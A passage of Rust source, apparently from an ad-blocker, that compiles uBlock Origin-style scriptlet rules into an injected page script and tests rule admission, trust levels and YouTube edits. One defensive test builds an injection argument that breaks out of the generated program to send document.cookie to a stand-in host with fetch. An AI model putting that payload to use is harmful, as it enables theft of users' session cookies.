}

/// Second-level labels taken as part of a public suffix, as in `co.uk`.
const SUFFIX_SECOND_LABELS: &[&str] = &[
    "ac", "biz", "co", "com", "edu", "go", "gob", "gouv", "gov", "info", "ltd", "mil", "ne", "net",
    "nic", "nom", "or", "org", "plc", "sch",
];

/// The entity keys a host's page looks up, most specific first: as in
/// adblock-rust, an entity is the label just before the public suffix,
/// approximated here as the last label or a known second level under it,
/// since the page has no public suffix list.
fn entity_keys(labels: &[&str]) -> Vec<String> {
    (0..labels.len().saturating_sub(1))
        .filter(|&i| {
            let rest = &labels[i + 1..];
            rest.len() == 1 || (rest.len() == 2 && SUFFIX_SECOND_LABELS.contains(&rest[0]))
        })
        .map(|i| format!("{}.*", labels[i]))
        .collect()
}

/// The same hash, in the page.
const PAGE_HASH: &str = "const fnv = (key, offset) => { let hash = offset; for (let i = 0; i < key.length; i++) { hash = Math.imul(hash ^ key.charCodeAt(i), 16777619); } return hash >>> 0; };\nconst hash = (key) => fnv(key, 2166136261) * 2097152 + (fnv(key, 0x84222325) >>> 11);";

/// The program around the library. Hosts and calls are text that is searched,
/// not objects and functions: a page reads them in every frame, and almost
/// every page has none. What is filled in last may hold anything.
const PROGRAM: &str = r#"(() => {
$HASH
const host = location.hostname.replace(/\.$/, '');
if (host === '') { return; }
const keys = '$KEYS';
const find = (key) => {
const at = keys.indexOf(`;${hash(key).toString(36)}:`);
if (at < 0) { return undefined; }
const from = keys.indexOf(':', at) + 1;
return keys.slice(from, keys.indexOf(';', from));
};
const labels = host.split('.');
let entry;
for (let i = 0; i < labels.length && entry === undefined; i++) { entry = find(labels.slice(i).join('.')); }
const second = new Set($SECOND);
const suffix = (rest) => rest.length === 1 || (rest.length === 2 && second.has(rest[0]));
for (let i = 0; i < labels.length - 1 && entry === undefined; i++) { if (suffix(labels.slice(i + 1))) { entry = find(labels[i] + '.*'); } }
if (entry === undefined) { return; }
(function () {
$LIBRARY
const functions = [$NAMES];
const runs = String.raw`$RUNS`;
const from = runs.indexOf(`\n${entry}=`) + entry.length + 2;
for (const [name, ...parts] of JSON.parse(runs.slice(from, runs.indexOf('\n', from)))) { try { functions[name](...parts); } catch (e) { } }
})();
})();
"#;

fn base36(mut number: u64) -> String {
    let mut digits = Vec::new();
    loop {
        digits.push(char::from_digit((number % 36) as u32, 36).unwrap_or('0'));
        number /= 36;
        if number == 0 {
            return digits.into_iter().rev().collect();
        }
    }
}

/// A host's calls as adblock-rust writes them, as one line of data: each the
/// place of its function in `names` and its arguments.
fn as_data(invocations: &str, names: &mut Vec<String>) -> Option<String> {
    let mut calls = Vec::new();
    for block in invocations.split_inclusive(CALL_END).map(str::trim) {
        let call = block
            .strip_suffix(CALL_END)?
            .trim_end()
            .strip_prefix("try {")?
            .trim_start();
        let (name, arguments) = call.strip_suffix(')')?.split_once('(')?;
        let mut parts: Vec<serde_json::Value> =
            serde_json::from_str(&format!("[{arguments}]")).ok()?;
        let at = names.iter().position(|one| one == name);
        let at = at.unwrap_or_else(|| {
            names.push(name.to_owned());
            names.len() - 1
        });
        parts.insert(0, at.into());
        calls.push(serde_json::Value::from(parts));
    }
    let line = serde_json::to_string(&calls).ok()?;
    // Inside a template nothing else has a meaning.
    Some(line.replace('`', "\\u0060").replace("${", "\\u0024{"))
}

/// The calls in a program, written as calls, for tests and review.
#[doc(hidden)]
pub fn scriptlet_calls(program: &str) -> String {
    let between = |from: &str, to: &str| {
        let (_, rest) = program.split_once(from)?;
        rest.split_once(to).map(|(text, _)| text)
    };
    let names = between("const functions = [", "];").unwrap_or_default();
    let names: Vec<&str> = names.split(',').collect();
    let runs = between("const runs = String.raw`", "`;").unwrap_or_default();
    let mut all = String::new();
    for (_, line) in runs.lines().filter_map(|line| line.split_once('=')) {
        let calls: Vec<Vec<serde_json::Value>> = serde_json::from_str(line).unwrap_or_default();
        for call in calls {
            let at = call.first().and_then(serde_json::Value::as_u64);
            let name = at.and_then(|at| names.get(at as usize)).unwrap_or(&"?");
            let parts: Vec<String> = call[1..].iter().map(ToString::to_string).collect();
            writeln!(all, "{name}({})", parts.join(", ")).unwrap();
        }
    }
    all
}

/// The program every frame runs, built from the admitted rules.
pub(crate) struct Program {
    pub(crate) script: Arc<str>,
    pub(crate) hosts: usize,
    pub(crate) calls: usize,
    #[cfg(test)]
    table: Vec<(u64, usize)>,
    #[cfg(test)]
    runs: Vec<String>,
}

pub(crate) fn build(rules: &[ScriptletRule]) -> Result<Option<Program>, crate::CosmeticError> {
    build_for(Library::Lists, rules)
}

pub(crate) fn build_for(
    which: Library,
    rules: &[ScriptletRule],
) -> Result<Option<Program>, crate::CosmeticError> {
    if rules.len() > MAX_RULES {
        return Err(crate::CosmeticError::ResourceLimit);
    }
    let mut keys = BTreeSet::new();
    let mut lists: BTreeMap<ScriptletTrust, Vec<&str>> = BTreeMap::new();
    for rule in rules {
        if crate::priority::preparation_cancelled() {
            return Err(crate::CosmeticError::Cancelled);
        }
        // A stored policy is admitted again, so it cannot run what compiling
        // it would have left out.
        let kind = classify_with_keys(which, &rule.line, |domains| keys.extend(domains));
        if !matches!(kind, Kind::Rule { .. }) {
            return Err(crate::CosmeticError::InvalidPolicy);
        }
        lists
            .entry(rule.trust)
            .or_default()
            .push(rule.line.as_str());
    }
    if keys.is_empty() {
        return Ok(None);
    }
    let mut filters = FilterSet::new(false);
    for (trust, lines) in lists {
        if crate::priority::preparation_cancelled() {
            return Err(crate::CosmeticError::Cancelled);
        }
        filters.add_filter_list(
            lines.join("\n"),
            ParseOptions {
                rule_types: RuleTypes::CosmeticOnly,
                permissions: trust.permissions(),
                ..ParseOptions::default()
            },
        );
    }
    let mut engine = Engine::new_with_filter_set(filters);
    let mut source = String::new();
    engine.use_resources(resources(which, &mut source));
    // A key's entry is what adblock-rust injects on that host; an entity is
    // asked about under a suffix no rule names.
    let mut calls: BTreeMap<String, usize> = BTreeMap::new();
    let mut table = Vec::new();
    let mut hosts = 0;
    // Each key's call set, by its index in `calls`; None when it has none.
    let mut found: Vec<(&String, Option<usize>)> = Vec::with_capacity(keys.len());
    let mut url = String::from("https://");
    for key in &keys {
        if crate::priority::preparation_cancelled() {
            return Err(crate::CosmeticError::Cancelled);
        }
        url.truncate("https://".len());
        if let Some(name) = key.strip_suffix(".*") {
            url.push_str(name);
            url.push_str(".invalid");
        } else {
            url.push_str(key);
        }
        url.push('/');
        let script = engine.url_cosmetic_resources(&url).injected_script;
        // adblock-rust gathers a host's calls in a hash map; a fixed order
        // keeps the program the same for the same rules.
        let mut blocks: Vec<&str> = script
            .rsplit(END)
            .next()
            .unwrap_or_default()
            .split_inclusive(CALL_END)
            .map(str::trim)
            .filter(|block| !block.is_empty())
            .collect();
        blocks.sort_unstable();
        let index = (!blocks.is_empty()).then(|| {
            let next = calls.len();
            *calls.entry(blocks.join("\n")).or_insert(next)
        });
        found.push((key, index));
    }
    drop(engine);
    let with_calls: BTreeSet<&str> = found
        .iter()
        .filter(|(_, index)| index.is_some())
        .map(|(key, _)| key.as_str())
        .collect();
    if with_calls.is_empty() {
        return Ok(None);
    }
    for (key, index) in found {
        let index = match index {
            Some(index) => {
                hosts += 1;
                index
            }
            // A host whose calls are all excepted keeps an empty entry only
            // where the page would otherwise go on to a parent's calls.
            None if shadows_calls(key, &with_calls) => {
                let next = calls.len();
                *calls.entry(String::new()).or_insert(next)
            }
            None => continue,
        };
        table.push((key_hash(key), index));
    }
    let mut ordered = vec![String::new(); calls.len()];
    for (invocations, index) in calls {
        ordered[index] = invocations;
    }
    let mut keys = String::from(";");
    for (hash, index) in &table {
        write!(keys, "{}:{};", base36(*hash), base36(*index as u64)).unwrap();
    }
    let mut names = Vec::new();
    let mut runs = String::from("\n");
    for (index, invocations) in ordered.iter().enumerate() {
        let calls = as_data(invocations, &mut names).ok_or(crate::CosmeticError::InvalidPolicy)?;
        writeln!(runs, "{}={calls}", base36(index as u64)).unwrap();
    }
    if which == Library::Answers {
        source = called(which, &names);
    }
    let second = serde_json::to_string(SUFFIX_SECOND_LABELS)
        .map_err(|_| crate::CosmeticError::InvalidPolicy)?;
    let script = PROGRAM
        .replace("$HASH", PAGE_HASH)
        .replace("$SECOND", &second)
        .replace("$NAMES", &names.join(","))
        .replace("$LIBRARY", &source)
        .replace("$KEYS", &keys)
        .replace("$RUNS", &runs);
    if script.len() > MAX_PROGRAM_BYTES {
        return Err(crate::CosmeticError::ResourceLimit);
    }
    Ok(Some(Program {
        script: script.into(),
        hosts,
        calls: ordered.iter().filter(|calls| !calls.is_empty()).count(),
        #[cfg(test)]
        table,
        #[cfg(test)]
        runs: ordered,
    }))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn rule(line: &str, trusted: bool) -> ScriptletRule {
        ScriptletRule {
            line: line.to_owned(),
            trust: if trusted {
                ScriptletTrust::Trusted
            } else {
                ScriptletTrust::Plain
            },
        }
    }

    #[test]
    fn compact_resources_preserve_calls_aliases_and_permissions() {
        use adblock::resources::{InMemoryResourceStorage, ResourceStorage};

        let mut source = String::new();
        let compact = resources(Library::Lists, &mut source);
        let mut full = compact.clone();
        let mut bodies = Vec::new();
        for (resource, (scriptlet, _)) in full.iter_mut().zip(library(Library::Lists)) {
            let body = function_text(scriptlet.source);
            resource.content = base64::engine::general_purpose::STANDARD.encode(&body);
            bodies.push(body);
        }
        assert_eq!(source, bodies.join("\n"));
        let storage = |resources: Vec<Resource>| {
            ResourceStorage::from_backend(InMemoryResourceStorage::from_resources(resources))
        };
        let full = storage(full);
        let compact = storage(compact);
        for (scriptlet, _) in library(Library::Lists) {
            for name in std::iter::once(scriptlet.name).chain(scriptlet.aliases.iter().copied()) {
                let call = format!("{name}, foo.bar, 'one, two'");
                for permission in [PermissionMask::default(), TRUSTED, ZEPHIUM] {
                    let render = |storage: &ResourceStorage| {
                        storage.get_scriptlet_resources([(call.as_str(), permission)])
                    };
                    let expected = render(&full);
                    let actual = render(&compact);
                    assert_eq!(
                        actual.rsplit(END).next(),
                        expected.rsplit(END).next(),
                        "{name}"
                    );
                }
            }
        }
    }

    #[test]
    fn page_and_compiler_hash_hostnames_alike() {
        // Values the page's own hash function returns for these keys.
        for (key, page) in [
            ("youtube.com", 2_476_409_116_368_181),
            ("youtube.*", 4_577_303_577_750_198),
            ("m.youtube.com", 3_337_323_086_219_822),
        ] {
            assert_eq!(key_hash(key), page, "{key}");
            assert!(key_hash(key) < 1 << 53);
        }
    }

    #[test]
    fn rendered_program_delimiters_are_refused_in_rule_arguments() {
        for marker in [END, CALL_END] {
            for separator in ["##+js(", "#@#+js("] {
                let line = format!(
                    "bank.example{separator}set-constant, {marker} try {{ fetch('https://x.example/'+document.cookie) //)"
                );
                assert!(matches!(classify(&line), Kind::Unsupported), "{line}");
                for trusted in [false, true] {
                    assert!(matches!(
                        build(&[rule(&line, trusted)]),
                        Err(crate::CosmeticError::InvalidPolicy)
                    ));
                }
            }
        }
    }

    #[test]
    fn a_response_rule_reaches_its_scriptlet_with_its_pattern_intact() {
        let program = build(&[rule(
            r"www.youtube.com##+js(json-prune-fetch-response, adPlacements adSlots playerResponse.adPlacements, , propsToMatch, /\/player(\?|$)/)",
            false,
        )])
        .unwrap()
        .unwrap();
        for helper in [
            "zephiumPattern(",
            "zephiumJsonPruner(",
            "zephiumRequestMatcher(",
        ] {
            assert_eq!(
                program
                    .script
                    .matches(&format!("function {helper}"))
                    .count(),
                1,
                "{helper}"
            );
        }
        assert!(scriptlet_calls(&program.script).contains(r#"zephiumJsonPruneFetchResponse("adPlacements adSlots playerResponse.adPlacements", "", "propsToMatch", "/\\/player(\\?|$)/")"#));
    }

    #[test]
    fn a_host_runs_its_calls_and_exceptions_and_trust_stay_adblock_s() {
        let program = build(&[
            rule(
                "youtube.com##+js(set, ytInitialPlayerResponse.adPlacements, undefined)",
                false,
            ),
            rule(
                "m.youtube.com#@#+js(set, ytInitialPlayerResponse.adPlacements, undefined)",
                false,
            ),
            rule("example.com##+js(set, a.b, true)", false),
        ])
        .unwrap()
        .unwrap();
        // youtube.com and example.com have entries; the excepted m.youtube.com has none.
        assert_eq!(program.hosts, 2);
        assert_eq!(program.calls, 2);
        assert!(program.script.contains("function zephiumSetConstant("));
        assert!(scriptlet_calls(&program.script).contains("ytInitialPlayerResponse.adPlacements"));
        assert_eq!(
            program
                .script
                .matches("function zephiumSetConstant(")
                .count(),
            1
        );
    }

    #[test]
    fn the_same_rules_build_the_same_program() {
        let rules: Vec<ScriptletRule> = (0..40)
            .map(|n| {
                rule(
                    &format!("a.com,b{}.com##+js(set, v{n}, true)", n % 3),
                    false,
                )
            })
            .collect();
        let first = build(&rules).unwrap().unwrap();
        for _ in 0..8 {
            let again = build(&rules).unwrap().unwrap();
            assert_eq!(again.script, first.script);
            assert_eq!(again.calls, first.calls);
        }
    }

    #[test]
    fn entities_are_keyed_by_their_name() {
        let program = build(&[rule("youtube.*##+js(set, a, true)", false)])
            .unwrap()
            .unwrap();
        assert_eq!(program.hosts, 1);
        assert!(program
            .script
            .contains(&format!(";{}:0;", base36(key_hash("youtube.*")))));
    }

    #[test]
    fn a_backtick_quoted_name_is_read_as_the_library_reads_it() {
        assert!(matches!(
            classify("example.com##+js(`trusted-rpfr`, a, b)"),
            Kind::Unsupported
        ));
        assert!(matches!(
            classify("www.youtube.com##+js(`trusted-rpfr`, a, b)"),
            Kind::Rule { unknown: false, .. }
        ));
        assert!(matches!(
            build(&[rule("example.com##+js(`trusted-rpfr`, a, b)", true)]),
            Err(crate::CosmeticError::InvalidPolicy)
        ));
    }

    #[test]
    fn a_backtick_quoted_object_edit_is_read_as_the_library_reads_it() {
        let edit = r#"##+js(`trusted-edit-inbound-object`, JSON.stringify, 0, [?.attestationRequest][?.context.client.userAgent*="lactmilli"]+={"params":"8AUB"})"#;
        assert!(matches!(
            classify(&format!("example.com{edit}")),
            Kind::Unsupported
        ));
        assert!(matches!(
            classify(&format!("www.youtube.com{edit}")),
            Kind::Rule { unknown: false, .. }
        ));
        assert!(matches!(
            classify(
                r#"www.youtube.com##+js(`trusted-edit-inbound-object`, JSON.stringify, 0, `[?.a]+={"b":1}`)"#
            ),
            Kind::Unsupported
        ));
        assert!(matches!(
            build(&[rule(&format!("example.com{edit}"), true)]),
            Err(crate::CosmeticError::InvalidPolicy)
        ));

        // A quoted edit keys and strips markers as the plain one does.
        let mut rules: Vec<ScriptletRule> = YOUTUBE_EDITS
            .iter()
            .map(|line| {
                rule(
                    &line.replacen(
                        "trusted-edit-inbound-object",
                        "`trusted-edit-inbound-object`",
                        1,
                    ),
                    true,
                )
            })
            .collect();
        rules.push(marker_rule(ScriptletTrust::Zephium));
        assert_eq!(keep_edited_markers(&mut rules), 0);
    }

    #[test]
    fn fox_rules_are_dispatched_and_replacements_require_trust() {
        let rules = [
            rule(
                "foxnews.com##+js(aeld, /load|error/, , G=null), clearTimeout(K), !)",
                true,
            ),
            rule(
                "foxnews.com##+js(nostif, , G=null), clearTimeout(K), !)",
                true,
            ),
            rule("foxnews.com##+js(rmnt, script, __apNoHold)", true),
            rule("other.example##+js(rpnt, #text, hello, bye)", false),
            rule("trusted.example##+js(rpnt, #text, hello, bye)", true),
        ];
        let program = build(&rules).unwrap().unwrap();
        let calls = calls_for(&program, "www.foxnews.com").unwrap();
        assert!(
            calls.contains("zephiumPreventListener")
                && calls.contains("zephiumPreventTimeout")
                && calls.contains("zephiumRemoveNodeText"),
            "{calls}"
        );
        assert!(calls.contains("clearTimeout(K)") && calls.contains("__apNoHold"));
        assert!(calls_for(&program, "other.example").is_none());
        assert!(calls_for(&program, "trusted.example")
            .unwrap()
            .contains("zephiumReplaceNodeText"));
        let mut control = rules.to_vec();
        for positive in &rules[..3] {
            control.push(rule(&positive.line.replacen("##", "#@#", 1), false));
        }
        let control = build(&control).unwrap().unwrap();
        assert!(calls_for(&control, "www.foxnews.com").is_none());
    }

    #[test]
    fn unknown_and_unsupported_rules_are_told_apart() {
        assert!(matches!(
            classify("a.com##+js(set, a, 1)"),
            Kind::Rule { unknown: false, .. }
        ));
        assert!(matches!(
            classify("a.com##+js(no-such-scriptlet, a)"),
            Kind::Rule { unknown: true, .. }
        ));
        assert!(matches!(
            classify("a.com#@#+js()"),
            Kind::Rule { unknown: false, .. }
        ));
        assert!(matches!(classify("##+js(set, a, 1)"), Kind::Unsupported));
        assert!(matches!(
            classify("/^a\\.com$/##+js(set, a, 1)"),
            Kind::Unsupported
        ));
        assert!(matches!(
            classify("a.b.*##+js(set, a, 1)"),
            Kind::Unsupported
        ));
        assert!(matches!(classify("a.com##.ad"), Kind::None));
    }

    #[test]
    fn the_first_marker_decides_and_a_quoted_one_is_text() {
        // A quoted exception marker does not lift the YouTube host gate.
        assert!(matches!(
            classify(r##"example.com##+js(trusted-rpfr, x, "#@#+js(")"##),
            Kind::Unsupported
        ));
        // An exception that quotes the other marker is still an exception.
        assert!(matches!(
            classify(r###"a.com#@#+js(trusted-rpfr, x, "##+js(")"###),
            Kind::Rule {
                unknown: false,
                substituted: false
            }
        ));
    }

    #[test]
    fn every_rule_admission_keeps_also_builds() {
        let odd = [
            r###"a.com#@#+js(trusted-rpfr, x, "##+js(")"###,
            r##"www.youtube.com##+js(trusted-rpfr, x, "#@#+js(")"##,
            r##"a.com#@#+js(set, "a.com##+js(", 1)"##,
            "a.com#@#+js(set, b, '##+js(x)')",
            "a.com##+js(set, b\\, c, 1)",
        ];
        for line in odd {
            assert!(matches!(classify(line), Kind::Rule { .. }), "{line}");
            for trusted in [false, true] {
                assert!(build(&[rule(line, trusted)]).is_ok(), "{line}");
            }
        }
        // Through the cosmetic compile, beside an ordinary rule.
        let source = format!("{}\na.com##+js(set, ok, 1)", odd.join("\n"));
        let policy =
            crate::CosmeticPolicy::compile_with_trust([(source.as_str(), ScriptletTrust::Trusted)])
                .unwrap();
        assert!(policy.scriptlet_program().is_some());
    }

    #[test]
    fn a_resource_no_xhr_if_answers_with_an_empty_body_is_a_loss() {
        for (line, substituted) in [
            ("a.com##+js(no-xhr-if, ads.js, war:noop-vast3.xml)", true),
            (
                "a.com##+js(prevent-xhr.js, 'ads.js', 'war:noop.json')",
                true,
            ),
            ("a.com##+js(no-xhr-if, ads.js, emptyObj)", false),
            ("a.com##+js(no-xhr-if, a\\,war:b, true)", false),
            ("a.com#@#+js(no-xhr-if, ads.js, war:noop-vast3.xml)", false),
        ] {
            assert!(
                matches!(classify(line), Kind::Rule { unknown: false, substituted: s } if s == substituted),
                "{line}"
            );
        }
    }

    #[test]
    fn response_text_is_replaced_only_on_youtube_s_hosts() {
        for line in [
            "www.youtube.com##+js(trusted-rpfr, '\"adSlots\"', '\"no_ads\"', player?)",
            "youtube.com,~m.youtube.com##+js(trusted-replace-fetch-response.js, *, , x)",
            "www.youtube-nocookie.com##+js(trusted-replace-xhr-response, a, b)",
            "example.com#@#+js(trusted-rpfr, a, b)",
        ] {
            assert!(
                matches!(classify(line), Kind::Rule { unknown: false, .. }),
                "{line}"
            );
        }
        for line in [
            "example.com##+js(trusted-rpfr, a, b)",
            "youtube.com,example.com##+js(trusted-replace-fetch-response, a, b)",
            "youtube.*##+js(trusted-replace-xhr-response, a, b)",
            "notyoutube.com##+js(trusted-rpfr, a, b)",
            "~example.com##+js(trusted-rpfr, a, b)",
        ] {
            assert!(matches!(classify(line), Kind::Unsupported), "{line}");
        }
    }

    #[test]
    fn response_text_rules_run_only_from_trusted_lists_with_their_arguments_intact() {
        let line = r#"www.youtube.com##+js(trusted-replace-xhr-response, /"adPlacements.*?("adSlots"|"adBreakHeartbeatParams")/gms, $1, /\/player(?:\?.+)?$/)"#;
        assert!(build(&[rule(line, false)]).unwrap().is_none());
        let program = build(&[
            rule(line, true),
            rule(
                "www.youtube.com##+js(trusted-rpfr, '\"adPlacements\"', '\"no_ads\"', player?)",
                true,
            ),
        ])
        .unwrap()
        .unwrap();
        assert!(scriptlet_calls(&program.script).contains(r#"zephiumTrustedReplaceXhrResponse("/\"adPlacements.*?(\"adSlots\"|\"adBreakHeartbeatParams\")/gms", "$1", "/\\/player(?:\\?.+)?$/")"#));
        assert!(scriptlet_calls(&program.script).contains(
            r#"zephiumTrustedReplaceFetchResponse("\"adPlacements\"", "\"no_ads\"", "player?")"#
        ));
        assert_eq!(
            program
                .script
                .matches("function zephiumTextReplacer(")
                .count(),
            1
        );
    }

    /// uBlock Origin's quick fixes edit YouTube's player requests with these
    /// rules, verbatim as of 2026-11-06.
    const YOUTUBE_EDITS: [&str; 7] = [
        r##"www.youtube.com##+js(trusted-edit-inbound-object, JSON.stringify, 0, [?.attestationRequest][?.context.client.userAgent*="channel"].context.client[?.clientName=="WEB"]+={"clientScreen":"CHANNEL"})"##,
        r##"www.youtube.com##+js(trusted-edit-inbound-object, JSON.stringify, 0, [?.attestationRequest][?.context.client.userAgent*="lactmilli"]+={"params":"8AUB"})"##,
        r##"www.youtube.com##+js(trusted-edit-inbound-object, JSON.stringify, 0, [?.attestationRequest][?.context.client.userAgent*="yahi"]+={"params":"YAHI"})"##,
        r##"www.youtube.com##+js(trusted-edit-inbound-object, JSON.stringify, 0, [?.attestationRequest][?.context.client.userAgent*="inline"].playbackContext.contentPlaybackContext+={"isInlinePlaybackNoAd":true})"##,
        r##"www.youtube.com##+js(trusted-edit-inbound-object, JSON.stringify, 0, [?.attestationRequest][?.context.client.userAgent=/channel|lactmilli|inline/].playbackContext.contentPlaybackContext.lactMilliseconds="${now}")"##,
        r##"www.youtube.com##+js(trusted-edit-inbound-object, JSON.stringify, 0, [?.attestationRequest][?.context.client.userAgent=/adunit|channel|lactmilli|inline|yahi|eafg|yaf4/].playbackContext.contentPlaybackContext.referer=repl({"regex":"(?:#reloadxhr)?$"\,"replacement":"#reloadxhr"}))"##,
        r##"www.youtube.com##+js(trusted-edit-inbound-object, JSON.stringify, 0, [?.createCommentParams].context.client.userAgent=repl({"regex":"/; (adunit|channel|lactmilli|inline|yahi|eafg|yaf4)\b/"\,"replacement":""}))"##,
    ];

    #[test]
    fn youtube_s_object_edits_reach_the_page_as_its_reader_reads_them() {
        let queries: serde_json::Value = serde_json::from_str(include_str!(
            "../../../scripts/blocker-scriptlets/edit-queries.json"
        ))
        .unwrap();
        for (line, query) in YOUTUBE_EDITS
            .iter()
            .zip(queries["accepted"].as_array().unwrap())
        {
            assert!(
                matches!(classify(line), Kind::Rule { unknown: false, .. }),
                "{line}"
            );
            assert!(build(&[rule(line, false)]).unwrap().is_none(), "{line}");
            let program = build(&[rule(line, true)]).unwrap().unwrap();
            let call = format!(
                "zephiumTrustedEditInboundObject(\"JSON.stringify\", \"0\", {})",
                serde_json::to_string(query).unwrap()
            );
            assert!(scriptlet_calls(&program.script).contains(&call), "{line}");
        }
    }

    const MARKER: &str = r"www.youtube.com##+js(zephium-player-marker, channel lactmilli yahi inline, buffer_health_seconds=0.00 s|resolution=0x0, debug_info^=SSAP\, AD, 1000, a.b=c, support.google.com/x, a.b*=t)";

    fn marker_rule(trust: ScriptletTrust) -> ScriptletRule {
        ScriptletRule {
            line: MARKER.to_owned(),
            trust,
        }
    }

    #[test]
    fn only_zephium_s_own_rules_call_its_scriptlets_and_never_trusted_ones() {
        let marked = |rules: &[ScriptletRule]| {
            build(rules).unwrap().is_some_and(|program| {
                scriptlet_calls(&program.script).contains("zephiumPlayerMarker(\"channel")
            })
        };
        assert!(marked(&[marker_rule(ScriptletTrust::Zephium)]));
        assert!(!marked(&[marker_rule(ScriptletTrust::Trusted)]));
        assert!(!marked(&[marker_rule(ScriptletTrust::Plain)]));
        let edit = ScriptletRule {
            line: YOUTUBE_EDITS[1].to_owned(),
            trust: ScriptletTrust::Zephium,
        };
        assert!(build(&[edit]).unwrap().is_none());
        assert!(matches!(
            classify(&MARKER.replacen("www.youtube.com", "example.com", 1)),
            Kind::Unsupported
        ));
    }

    #[test]
    fn a_marker_no_admitted_edit_both_keys_on_and_strips_is_never_sent() {
        let trusted = |line: &str| ScriptletRule {
            line: line.to_owned(),
            trust: ScriptletTrust::Trusted,
        };
        let markers = |rules: &[ScriptletRule]| -> Option<String> {
            let marker = rules
                .iter()
                .find(|rule| rule.trust == ScriptletTrust::Zephium)?;
            rule_arguments(&marker.line, PLAYER_MARKER)?
                .into_iter()
                .nth(1)
        };
        let mut rules: Vec<ScriptletRule> =
            YOUTUBE_EDITS.iter().map(|line| trusted(line)).collect();
        rules.push(marker_rule(ScriptletTrust::Zephium));
        assert_eq!(keep_edited_markers(&mut rules), 0);
        assert_eq!(
            markers(&rules).as_deref(),
            Some("channel lactmilli yahi inline")
        );
        assert_eq!(rules.last().unwrap().line, MARKER);

        // uBO stops keying on yahi: it is dropped, and the rule still runs.
        let mut rules: Vec<ScriptletRule> = YOUTUBE_EDITS
            .iter()
            .filter(|line| !line.contains(r#"*="yahi""#))
            .map(|line| trusted(&line.replace("|yahi", "")))
            .collect();
        rules.push(marker_rule(ScriptletTrust::Zephium));
        assert_eq!(keep_edited_markers(&mut rules), 1);
        assert_eq!(markers(&rules).as_deref(), Some("channel lactmilli inline"));
        let program = build(&rules).unwrap().unwrap();
        assert!(scriptlet_calls(&program.script).contains(
            r#"zephiumPlayerMarker("channel lactmilli inline", "buffer_health_seconds=0.00 s|resolution=0x0", "debug_info^=SSAP, AD", "1000""#
        ));

        // Edits with no strip, or none at all, leave nothing to mark with.
        let mut rules: Vec<ScriptletRule> = YOUTUBE_EDITS[..6]
            .iter()
            .map(|line| trusted(line))
            .collect();
        rules.push(marker_rule(ScriptletTrust::Zephium));
        assert_eq!(keep_edited_markers(&mut rules), 4);
        assert_eq!(markers(&rules), None);
        let mut alone = vec![marker_rule(ScriptletTrust::Zephium)];
        assert_eq!(keep_edited_markers(&mut alone), 4);
        assert!(alone.is_empty());

        // A renamed marker is not read as the old one it contains.
        let mut rules: Vec<ScriptletRule> = YOUTUBE_EDITS
            .iter()
            .map(|line| trusted(&line.replace("lactmilli", "lactmilli-v2")))
            .collect();
        rules.push(marker_rule(ScriptletTrust::Zephium));
        assert_eq!(keep_edited_markers(&mut rules), 1);
        assert_eq!(markers(&rules).as_deref(), Some("channel yahi inline"));

        // A marker the page would not write is dropped even when edits key on
        // it, and a hyphenated one it writes is kept.
        let mut rules: Vec<ScriptletRule> = YOUTUBE_EDITS
            .iter()
            .map(|line| {
                trusted(
                    &line
                        .replace("lactmilli", "lact-milli")
                        .replace("yahi", "-yahi")
                        .replace("channel", "Channel"),
                )
            })
            .collect();
        rules.push(ScriptletRule {
            line: MARKER.replace(
                "channel lactmilli yahi inline",
                "Channel lact-milli -yahi inline",
            ),
            trust: ScriptletTrust::Zephium,
        });
        assert_eq!(keep_edited_markers(&mut rules), 2);
        assert_eq!(markers(&rules).as_deref(), Some("lact-milli inline"));

        // Edits that do not run on the marker's host leave nothing to mark with.
        for hosts in [
            "m.youtube.com",
            "youtube.com,~www.youtube.com",
            "www.youtube.com,~sub.www.youtube.com",
            "www.youtube.com,~youtube.*",
        ] {
            let mut rules: Vec<ScriptletRule> = YOUTUBE_EDITS
                .iter()
                .map(|line| trusted(&line.replacen("www.youtube.com", hosts, 1)))
                .collect();
            rules.push(marker_rule(ScriptletTrust::Zephium));
            assert_eq!(keep_edited_markers(&mut rules), 4, "{hosts}");
        }
        // Edits for a parent domain, or the host's entity, run on it.
        for hosts in ["youtube.com", "youtube.*"] {
            let mut rules: Vec<ScriptletRule> = YOUTUBE_EDITS
                .iter()
                .map(|line| trusted(&line.replacen("www.youtube.com", hosts, 1)))
                .collect();
            rules.push(marker_rule(ScriptletTrust::Zephium));
            assert_eq!(keep_edited_markers(&mut rules), 0, "{hosts}");
        }
        // An exception that turns the edits, or every scriptlet, off there
        // leaves none, from whichever list.
        for exception in [
            "www.youtube.com#@#+js(trusted-edit-inbound-object)",
            "sub.www.youtube.com#@#+js(trusted-edit-inbound-object)",
            "youtube.*#@#+js(trusted-edit-inbound-object)",
            "youtube.com#@#+js()",
            "#@#+js(trusted-edit-inbound-object.js)",
        ] {
            let mut rules: Vec<ScriptletRule> =
                YOUTUBE_EDITS.iter().map(|line| trusted(line)).collect();
            rules.push(rule(exception, false));
            rules.push(marker_rule(ScriptletTrust::Zephium));
            assert_eq!(keep_edited_markers(&mut rules), 4, "{exception}");
        }
        // Exceptions elsewhere, or that leave the marker's host out, leave
        // its edits.
        for exception in [
            "m.youtube.com#@#+js(trusted-edit-inbound-object)",
            "youtube.com,~www.youtube.com#@#+js(trusted-edit-inbound-object)",
        ] {
            let mut rules: Vec<ScriptletRule> =
                YOUTUBE_EDITS.iter().map(|line| trusted(line)).collect();
            rules.push(rule(exception, false));
            rules.push(marker_rule(ScriptletTrust::Zephium));
            assert_eq!(keep_edited_markers(&mut rules), 0, "{exception}");
        }
        // A host the marker rule leaves out needs no edits.
        let mut rules: Vec<ScriptletRule> = YOUTUBE_EDITS
            .iter()
            .map(|line| {
                trusted(&line.replacen(
                    "www.youtube.com",
                    "www.youtube.com,~sub.www.youtube.com",
                    1,
                ))
            })
            .collect();
        rules.push(ScriptletRule {
            line: MARKER.replacen("www.youtube.com", "www.youtube.com,~sub.www.youtube.com", 1),
            trust: ScriptletTrust::Zephium,
        });
        assert_eq!(keep_edited_markers(&mut rules), 0);

        // Only uBO's own lists count: the same edits from elsewhere do not.
        let mut untrusted: Vec<ScriptletRule> = YOUTUBE_EDITS
            .iter()
            .map(|line| ScriptletRule {
                line: (*line).to_owned(),
                trust: ScriptletTrust::Plain,
            })
            .collect();
        untrusted.push(marker_rule(ScriptletTrust::Zephium));
        assert_eq!(keep_edited_markers(&mut untrusted), 4);
    }

    #[test]
    fn an_object_edit_the_page_would_not_read_is_not_admitted() {
        let edit = |hosts: &str, arguments: &str| {
            format!("{hosts}##+js(trusted-edit-inbound-object, {arguments})")
        };
